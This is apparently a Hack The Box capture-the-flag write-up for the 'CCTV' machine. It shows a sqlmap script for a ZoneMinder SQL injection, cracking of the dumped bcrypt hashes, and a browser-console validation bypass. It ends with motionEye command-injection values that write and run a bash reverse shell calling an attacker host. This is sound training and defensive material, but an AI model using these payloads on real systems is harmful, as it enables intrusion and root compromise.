
# Hack The Box — CCTV Write-Up
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** CCTV  
**Category:** Seasonal Machine  
**Operating System:** Linux  
**Initial Access:** ZoneMinder SQL Injection — CVE-2024-51482  
**Privilege Escalation:** motionEye Command Injection — CVE-2025-60787

---

## 1. Reconnaissance and Service Enumeration

I started by scanning the target to identify open ports and the services running on them.

### Initial Nmap Scan

**Attacker machine:**

```bash
iamwhoiam@stp369:~$ nmap -sS <TARGET_IP>
```

The scan identified two accessible services:

| Port | Service |
|---|---|
| 22 | SSH |
| 80 | HTTP |

I then performed additional service and version detection to gather more information.

```bash
iamwhoiam@stp369:~$ nmap -sS -sV <TARGET_IP>
```

The results identified OpenSSH 9.6p1 and Apache HTTP Server 2.4.58.

To collect default script information, I ran another scan:

```bash
iamwhoiam@stp369:~$ nmap -sS -sC <TARGET_IP>
```

The HTTP service redirected requests to:

```text
http://cctv.htb/
```

I added the hostname to my local hosts file:

```bash
iamwhoiam@stp369:~$ echo "<TARGET_IP> cctv.htb" | sudo tee -a /etc/hosts
```

### Website Enumeration

After opening the website, I found a ZoneMinder CCTV management interface.

I also performed directory enumeration using tools such as `ffuf` and `feroxbuster`, but this did not reveal anything particularly useful.

One important discovery was that the application accepted the default ZoneMinder credentials:

```text
Username: admin
Password: admin
```

Using these credentials, I was able to access the administration dashboard.

The dashboard revealed the installed version:

```text
ZoneMinder v1.37.63
```

This version information provided a useful starting point for vulnerability research.

---

## 2. Initial Access — ZoneMinder SQL Injection

After identifying the ZoneMinder version, I searched for known vulnerabilities affecting it.

The research led to **CVE-2024-51482**, a Boolean-based SQL injection vulnerability affecting ZoneMinder.

The vulnerability could allow an attacker to retrieve information from the application's database.

Reference: [CVE-2024-51482 — ZoneMinder Security Advisory](https://github.com/ZoneMinder/zoneminder/security/advisories/GHSA-qm8h-3xvf-m7j3)

### Step 1: Obtain the Session Cookie

Since I had already logged in to the ZoneMinder dashboard, I retrieved the active session cookie from the browser.

The cookie name was:

```text
ZMSESSID
```

I used the session value when sending requests to the vulnerable endpoint.

### Step 2: Enumerate the Databases with SQLMap

The vulnerable parameter was `tid` in the following endpoint:

```text
/zm/index.php?view=request&request=event&action=removetag&tid=1
```

I prepared a shell script named `zmPoC.sh` to automate the database enumeration.

**zmPoC.sh**

```bash
#!/bin/bash

sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' \
    --cookie="ZMSESSID=<SESSION_COOKIE>" \
    -p tid \
    --dbms=mysql \
    --batch \
    --dbs
```

I executed the script from my attacking machine:

```bash
iamwhoiam@stp369:~$ chmod +x zmPoC.sh
iamwhoiam@stp369:~$ ./zmPoC.sh
```

SQLMap used the session cookie to test the parameter and enumerate the available databases.

The process was relatively slow because the injection relied on Boolean-based responses and required time-based adjustments.

Eventually, SQLMap identified three databases:

```text
information_schema
performance_schema
zm
```

The `zm` database was particularly interesting because it belonged to the ZoneMinder application.

### Step 3: Extract User Information

I wanted to inspect the application's user records, so I targeted the `Users` table inside the `zm` database.

Before running the next enumeration, I removed SQLMap's cached output:

```bash
iamwhoiam@stp369:~$ rm -rf ~/.local/share/sqlmap/output/<TARGET_IP>
```

I then used SQLMap to enumerate the table and retrieve its contents.

The database contained two user accounts:

| Username | Password Hash |
|---|---|
| superadmin | `$2y$10$cmytVWFRnt1XfqsItsJRVe/ApxWxcIFQcURnm5N.rhlULwM0jrtbm` |
| mark | `$2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.` |

Both password values were stored as bcrypt hashes.

The `$2y$10$` prefix indicates bcrypt with a cost factor of 10.

### Step 4: Crack Mark's Password Hash

Instead of immediately attempting to crack both hashes, I focused on the `mark` account first.

I saved its hash into a file named `markhash.txt`.

```bash
iamwhoiam@stp369:~$ echo '$2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.' > markhash.txt
```

I verified that the hash was saved correctly:

```bash
iamwhoiam@stp369:~$ cat markhash.txt
```

Next, I used John the Ripper with the RockYou wordlist:

```bash
iamwhoiam@stp369:~$ john markhash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

John successfully recovered the password.

```text
<MARK_PASSWORD>
```

### Step 5: SSH Access as Mark

With the recovered credentials, I attempted to authenticate to the target through SSH.

```bash
iamwhoiam@stp369:~$ ssh mark@cctv.htb
```

The login was successful, giving me access to the system as `mark`.

```text
mark@cctv:~$
```

---

## 3. Local Enumeration as Mark

After obtaining SSH access, I checked the contents of the user's home directory.

```bash
mark@cctv:~$ ls -la
```

The expected `user.txt` file was not present.

I moved to `/home` to check whether other user directories existed.

```bash
mark@cctv:~$ cd /home
mark@cctv:/home$ ls
```

The output showed two directories:

```text
mark
sa_mark
```

I attempted to access the second directory:

```bash
mark@cctv:/home$ cd sa_mark
```

However, access was denied:

```text
-bash: cd: sa_mark: Permission denied
```

This suggested that the user flag was stored under the `sa_mark` account and that further privilege escalation would be required.

### Inspecting Local Accounts

I examined the system's account information:

```bash
mark@cctv:~$ cat /etc/passwd
```

Among the listed accounts, two entries stood out:

```text
mark:x:1000:1000:mark:/home/mark:/bin/bash
sa_mark:x:1001:1001::/home/sa_mark:/bin/sh
```

I also noticed service accounts associated with `postfix` and `motion`.

Since the machine was named CCTV, the `motion` service looked particularly relevant.

Motion is a surveillance and motion-detection application that can process camera streams and perform actions based on its configuration. I decided to investigate how it was configured on this system.

---

## 4. Discovering the motionEye Service

### Step 1: Locate the Configuration Files

I searched the filesystem for Motion's configuration file.

```bash
mark@cctv:~$ find / -name "motion.conf" 2>/dev/null
```

The search returned:

```text
/etc/motioneye/motion.conf
/etc/motion/motion.conf
```

I inspected the configuration managed by motionEye:

```bash
mark@cctv:~$ cat /etc/motioneye/motion.conf
```

The file contained the following information:

```text
# @admin_username admin
# @normal_username user
# @admin_password <HASH_OR_PASSWORD_VALUE>
# @lang en
# @enabled on
# @normal_password

setup_mode off
webcontrol_port 7999
webcontrol_interface 1
webcontrol_localhost on
webcontrol_parms 2

camera camera-1.conf
```

Two details were particularly useful:

- The configuration exposed information about the motionEye login accounts.
- The Motion web-control interface was configured to use port `7999`.

### Step 2: Identify Listening Services

I checked the listening TCP ports to identify locally hosted applications.

```bash
mark@cctv:~$ ss -tlnp
```

The output included several services bound to localhost:

```text
127.0.0.1:8765
127.0.0.1:8888
127.0.0.1:9081
127.0.0.1:8554
127.0.0.1:7999
127.0.0.1:1935
127.0.0.1:3306
127.0.0.1:33060
```

The service on port `8765` was especially interesting because it hosted the motionEye web interface.

### Step 3: Identify the Application Version

The provided `pID.sh` script helped identify the services running on the local ports.

```bash
mark@cctv:~$ ./pID.sh
```

The response from port `8765` included:

```text
HTTP/1.1 200 OK
Server: motionEye/0.43.1b4
Content-Type: text/html; charset=UTF-8
```

This confirmed that the application was running:

```text
motionEye v0.43.1b4
```

---

## 5. Accessing motionEye Through SSH Port Forwarding

Because the motionEye interface was bound to localhost, I could not access it directly from my attacking machine.

I used SSH local port forwarding to expose the remote service locally.

**Attacker machine:**

```bash
iamwhoiam@stp369:~$ ssh -L 8765:127.0.0.1:8765 mark@cctv.htb
```

After establishing the tunnel, I opened the following address in my browser:

```text
http://127.0.0.1:8765/
```

The motionEye login page appeared.

Using the credentials recovered from the configuration file, I was able to access the interface.

I then confirmed the application version through the web interface.

---

## 6. Privilege Escalation — motionEye Command Injection

Further research into motionEye revealed **CVE-2025-60787**.

Reference: [Exploit-DB — CVE-2025-60787](https://www.exploit-db.com/exploits/52481)

The vulnerability involved insufficient validation of user-controlled configuration values.

The web interface relied on client-side JavaScript validation. By overriding the validation function in the browser, it was possible to submit values that would normally be rejected.

Certain Motion configuration fields could then be abused to introduce shell syntax. When the configuration was processed, this could result in command execution.

### Step 1: Bypass Client-Side Validation

I opened the browser's developer console while logged into motionEye.

I replaced the validation function with one that always returned `true`:

```javascript
configUiValid = function() {
    return true;
};
```

This bypassed the client-side validation check and allowed the interface to accept the crafted configuration value.

### Step 2: Prepare the Reverse Shell Script

The next step was to prepare a shell script on the target that would connect back to my attacking machine.

The payload used the Image File Name configuration field under:

```text
Settings → Still Images → Image File Name
```

I entered the following value:

```text
$(echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1' > /tmp/rce.sh).%Y-%m-%d-%H-%M-%S
```

After entering the value, I applied the configuration.

### Step 3: Start a Listener

On my attacking machine, I started Netcat on port `4444`.

```bash
iamwhoiam@stp369:~$ nc -lvnp 4444
```

The listener waited for the target to establish a connection.

### Step 4: Trigger Command Execution

The modified configuration needed to be processed by Motion before the command would execute.

The original approach used the camera's **Snapshot** button to trigger the relevant processing.

I updated the Image File Name field with the command to execute the previously created script:

```text
$(bash /tmp/rce.sh).%Y-%m-%d-%H-%M-%S
```

I applied the setting and then triggered a snapshot from the camera interface.

This caused the configured command to execute.

### Step 5: Receive the Root Shell

Returning to the Netcat listener, I received a connection from the target.

The shell prompt showed:

```text
root@cctv:/etc/motioneye#
```

I verified the current identity:

```bash
root@cctv:/etc/motioneye# id
```

The result confirmed that the command was running with root privileges.

This provided full administrative access to the machine.

---

## 7. Retrieving Both Flags

With root access, I could access both the root user's files and the protected `sa_mark` home directory.

### Root Flag

I moved to the root user's home directory:

```bash
root@cctv:/etc/motioneye# cd /root
root@cctv:~# ls
```

The directory contained:

```text
clean_logs.sh
docker-binaries
files
root.txt
snap
```

I retrieved the root flag:

```bash
root@cctv:~# cat root.txt
```

```text
<ROOT_FLAG>
```

### User Flag

I then accessed the previously restricted directory:

```bash
root@cctv:~# cd /home/sa_mark
root@cctv:/home/sa_mark# ls
```

The directory contained:

```text
SecureVision Staff Announcement.pdf
user.txt
```

Finally, I read the user flag:

```bash
root@cctv:/home/sa_mark# cat user.txt
```

```text
<USER_FLAG>
```

Both flags were successfully recovered.

![](images/2.png)
---

## 8. Attack Chain Summary

| Stage | Technique |
|---|---|
| Reconnaissance | Nmap port and service enumeration |
| Web discovery | ZoneMinder CCTV application |
| Initial access | Default ZoneMinder credentials |
| Vulnerability identification | CVE-2024-51482 |
| Database enumeration | SQLMap Boolean-based SQL injection |
| Credential recovery | John the Ripper and bcrypt hash cracking |
| User access | SSH login as `mark` |
| Local enumeration | Account and service configuration inspection |
| Application discovery | motionEye v0.43.1b4 |
| Privilege escalation | CVE-2025-60787 command injection |
| Root access | Reverse shell running as root |
| Flags | `/home/sa_mark/user.txt` and `/root/root.txt` |

## 9. Key Takeaways

- Default credentials should always be checked when assessing web applications.
- SQL injection vulnerabilities can expose sensitive application data, including password hashes.
- Password hashes should be stored securely, but weak passwords can still be recovered through offline cracking.
- Localhost-only services may be accessible through SSH port forwarding.
- Configuration files can expose sensitive credentials and reveal additional attack surfaces.
- Client-side validation is not a security boundary; important validation must also happen on the server.
- Applications that process user-controlled configuration values must prevent shell interpretation and command injection.
- Services running with elevated privileges can turn an application vulnerability into complete host compromise.

**Disclaimer:** This write-up is intended for educational use in authorized environments such as Hack The Box. Do not perform these tests against systems without explicit permission.
